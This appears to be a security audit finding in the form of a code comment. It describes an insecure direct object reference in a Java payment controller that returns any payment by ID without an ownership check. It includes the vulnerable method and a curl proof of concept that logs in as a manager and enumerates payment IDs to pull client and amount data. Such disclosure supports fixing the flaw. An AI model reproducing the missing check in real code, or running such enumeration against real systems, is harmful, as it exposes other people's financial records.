// VUL-006: IDOR — admin GET /api/payments/{id} has no ownership check
//
// Any authenticated user with role ADMIN or MANAGER can read ANY payment
// by ID, including payments belonging to other clients.
// The controller simply calls findById(paymentId) with no authorization filter.
//
// Vulnerable code (PaymentManagementController.java):

@GetMapping("/{id}")
public ResponseEntity<PaymentResponse> getPaymentById(
    @PathVariable("id") @Positive Long paymentId
) {
    // BUG: no check that this payment belongs to the requesting admin's scope
    // or that a MANAGER cannot enumerate all payment IDs
    PaymentResponse payment = paymentManagementService.findById(paymentId);
    return new ResponseEntity<>(payment, HttpStatus.OK);
}

// PoC — enumerate all payments as MANAGER:
// TOKEN=$(curl -s -X POST http://localhost:8080/api/auth/login \
//   -H "Content-Type: application/json" \
//   -d '{"email":"manager@paysystem.kg","password":"password"}' | jq -r .accessToken)
//
// for id in $(seq 1 200); do
//   curl -s -H "Authorization: Bearer $TOKEN" \
//     http://localhost:8080/api/admin/payments/$id | jq '{id:.id,client:.clientId,amount:.amount}'
// done
//
// A MANAGER can read payment data for ALL clients, not just their own scope.
